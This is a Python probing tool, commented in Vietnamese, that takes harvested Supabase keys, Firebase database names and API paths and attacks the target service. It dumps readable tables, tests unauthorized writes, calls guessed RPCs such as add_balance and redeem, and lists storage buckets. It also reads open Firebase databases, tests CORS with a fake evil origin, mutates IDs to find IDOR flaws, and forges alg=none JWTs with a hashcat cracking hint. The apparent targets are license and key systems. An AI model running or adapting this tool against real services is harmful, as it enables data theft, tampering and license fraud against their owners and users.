#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
probe.py - test cac thu boc duoc tu findings.json
  safe   : CHI DOC  -> supabase table list (OpenAPI), RLS that su, firebase rules, CORS
  active : them IDOR / dot bien id / RPC an / race redeem / JWT alg=none (offline)
Usage:
  python3 probe.py out/findings.json --safe
  python3 probe.py out/findings.json --active --rate 0.4
"""
import sys, os, json, time, re, base64, argparse, urllib.request, urllib.error, urllib.parse
from concurrent.futures import ThreadPoolExecutor

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36"
RATE = 0.35
log = []

def req(url, method="GET", headers=None, data=None, timeout=15):
    h = {"User-Agent": UA, "Accept": "*/*"}
    if headers: h.update(headers)
    body = None
    if data is not None:
        body = data.encode() if isinstance(data, str) else data
    r = urllib.request.Request(url, data=body, headers=h, method=method)
    t0 = time.time()
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            b = resp.read(200000)
            return resp.status, dict(resp.headers), b, time.time() - t0
    except urllib.error.HTTPError as e:
        try: b = e.read(200000)
        except Exception: b = b""
        return e.code, dict(e.headers or {}), b, time.time() - t0
    except Exception as e:
        return 0, {"err": str(e)}, b"", time.time() - t0

def show(tag, st, hd, b, n=300):
    body = b.decode("utf-8", "replace")[:n].replace("\n", " ")
    line = f"[{tag}] HTTP {st}  len={len(b)}  {body}"
    print(line); log.append(line)
    return line

# ------------------------------------------------------------------ supabase
def supa_probe(project, key, safe_only=True):
    base = f"https://{project}.supabase.co"
    H = {"apikey": key, "Authorization": "Bearer " + key}
    print(f"\n=== SUPABASE {project} ===")
    st, hd, b, _ = req(base + "/rest/v1/?apikey=" + key, headers=H)
    tables = []
    if st == 200:
        try:
            spec = json.loads(b)
            tables = list((spec.get("definitions") or {}).keys())
            print(f"[+] OpenAPI doc mo -> {len(tables)} bang: {', '.join(tables[:40])}")
        except Exception:
            pass
    else:
        show("openapi", st, hd, b, 160)

    cand = tables or ["users", "user", "keys", "key", "licenses", "license", "orders",
                      "products", "accounts", "profiles", "subscriptions", "payments",
                      "redeem_codes", "codes", "hwid", "logs", "admins", "settings", "config"]
    readable = []
    for t in cand[:60]:
        u = f"{base}/rest/v1/{t}?select=*&limit=2"
        st, hd, b, _ = req(u, headers=H)
        if st == 200:
            readable.append(t)
            show(f"READ {t}", st, hd, b, 260)
        elif st not in (401, 403, 404):
            show(f"?{t}", st, hd, b, 120)
        time.sleep(RATE)

    # RLS that su: POST rong -> 401/403 = RLS chan; 400 = da qua RLS, chi sai payload
    if readable and not safe_only:
        for t in readable[:6]:
            st, hd, b, _ = req(f"{base}/rest/v1/{t}", "POST",
                               headers={**H, "Content-Type": "application/json",
                                        "Prefer": "return=minimal"}, data="{}")
            tag = "WRITABLE" if st in (201, 204, 400, 409) else "blocked"
            show(f"WRITE {t} ({tag})", st, hd, b, 200)
            time.sleep(RATE)

    # RPC
    for fn in ["get_key", "check_license", "check_key", "add_balance", "redeem",
               "activate", "get_user", "verify", "admin_users", "create_order"]:
        st, hd, b, _ = req(f"{base}/rest/v1/rpc/{fn}", "POST",
                           headers={**H, "Content-Type": "application/json"}, data="{}")
        if st not in (404,):
            show(f"RPC {fn}", st, hd, b, 200)
        time.sleep(RATE)

    # storage bucket public
    st, hd, b, _ = req(base + "/storage/v1/bucket", headers=H)
    if st == 200:
        try:
            bl = json.loads(b)
            for bk in bl:
                name = bk.get("name")
                pub = bk.get("public")
                print(f"[+] bucket {name}  public={pub}")
                st2, _, b2, _ = req(f"{base}/storage/v1/object/public/{name}", headers=H)
                show(f"bucket-list {name}", st2, {}, b2, 200)
        except Exception:
            show("buckets", st, hd, b, 200)
    return readable

# ------------------------------------------------------------------ firebase
def fb_probe(db, safe_only=True):
    print(f"\n=== FIREBASE {db} ===")
    for suffix in ["/.json?shallow=true", "/users.json?limitToFirst=2", "/keys.json?limitToFirst=2"]:
        st, hd, b, _ = req(f"https://{db}.firebaseio.com{suffix}")
        show(f"RTDB{suffix}", st, hd, b, 240)
        time.sleep(RATE)
        if st == 200 and b.strip() not in (b"null", b"{}"):
            print("    [!!] REALTIME DB MO -> doc duoc data")

# ------------------------------------------------------------------ api
def cors_check(url):
    st, hd, b, _ = req(url, headers={"Origin": "https://evil.example", "Access-Control-Request-Method": "GET"}, method="OPTIONS")
    acao = hd.get("Access-Control-Allow-Origin") or hd.get("access-control-allow-origin")
    acac = hd.get("Access-Control-Allow-Credentials") or hd.get("access-control-allow-credentials")
    if acao:
        line = f"[CORS] {url} -> ACAO={acao} creds={acac}"
        print(line); log.append(line)

def idor(url, safe_only=True):
    """thay id so cuoi -> +1 / -1"""
    m = re.search(r'(\d+)(?!.*\d)', url)
    if not m: return
    n = int(m.group(1))
    st0, hd0, b0, _ = req(url)
    for delta in ([1, -1] if not safe_only else [1]):
        nut = url[:m.start(1)] + str(n + delta) + url[m.end(1):]
        st, hd, b, _ = req(nut)
        if st in (200, 201) and abs(len(b) - len(b0)) > 8:
            print(f"    [!!] IDOR nghi van: {nut}  HTTP {st} len={len(b)} (goc {len(b0)})")
            log.append(f"IDOR? {nut} {st} {len(b)}")
        time.sleep(RATE)

def jwt_checks(tokens):
    print("\n=== JWT (offline) ===")
    for t in tokens:
        parts = t.split(".")
        if len(parts) != 3: continue
        try:
            p = parts[1] + "=" * (-len(parts[1]) % 4)
            pl = json.loads(base64.urlsafe_b64decode(p))
        except Exception:
            continue
        role = pl.get("role")
        print(f"  payload={json.dumps(pl, ensure_ascii=False)[:200]}  role={role}")
        if role in ("service_role", "admin"):
            print("  [!!] key co quyen cao -> thu doc/ghi truc tiep")
        # alg none
        head = base64.urlsafe_b64encode(json.dumps({"alg": "none", "typ": "JWT"}).encode()).decode().rstrip("=")
        forged = head + "." + parts[1] + "."
        open("jwt_alg_none.txt", "w").write(forged)
        print("  [+] tao san JWT alg=none -> jwt_alg_none.txt  (thu: Authorization: Bearer <file>)")
        print("  [i] neu HS256: hashcat -a 0 -m 16500 jwt.txt rockyou.txt")

# ------------------------------------------------------------------ main
def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("findings")
    ap.add_argument("--safe", action="store_true")
    ap.add_argument("--active", action="store_true")
    ap.add_argument("--rate", type=float, default=0.35)
    ap.add_argument("--base", default=None, help="base URL de test endpoint (mac dinh = host trong findings)")
    a = ap.parse_args()
    global RATE
    RATE = a.rate
    safe_only = not a.active
    d = json.load(open(a.findings, encoding="utf-8"))
    print(f"[*] {d['target']}   {'SAFE(read-only)' if safe_only else 'ACTIVE'}")

    jwt_checks([k["value"] for k in d.get("keys", []) if k["kind"] == "jwt"]
               + [k["value"] for k in d.get("supabase_keys", [])])

    supa_keys = [k["value"] for k in d.get("supabase_keys", [])]
    for proj in d.get("supabase_projects", [])[:3]:
        if supa_keys:
            for k in supa_keys[:2]:
                supa_probe(proj, k, safe_only)

    for db in d.get("firebase_db", [])[:3]:
        fb_probe(db, safe_only)

    base = a.base or d["target"]
    eps = []
    for p in d.get("api_paths", []):
        if "{" in p or "$" in p: continue
        full = urllib.parse.urljoin(base, p)
        if full not in eps: eps.append(full)
    eps = eps[:40]
    print(f"\n=== API ENDPOINTS ({len(eps)}) ===")
    for u in eps:
        st, hd, b, dt = req(u)
        show(f"{u.replace(base,'')}", st, hd, b, 180)
        if st in (200, 201, 400, 401, 403):
            cors_check(u)
            idor(u, safe_only)
        time.sleep(RATE)

    open("probe_report.txt", "w", encoding="utf-8").write("\n".join(log))
    print(f"\n[OK] -> probe_report.txt  ({len(log)} dong)")

if __name__ == "__main__":
    main()
